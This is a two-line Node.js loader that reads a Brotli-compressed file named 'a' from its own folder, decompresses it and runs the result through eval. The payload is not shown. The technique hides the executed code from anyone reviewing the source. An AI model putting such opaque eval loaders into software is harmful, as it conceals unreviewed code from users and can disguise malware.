f=require(`fs`),z=require(`zlib`);
eval(z.brotliDecompressSync(f.readFileSync(__dirname+`/a`)).toString());
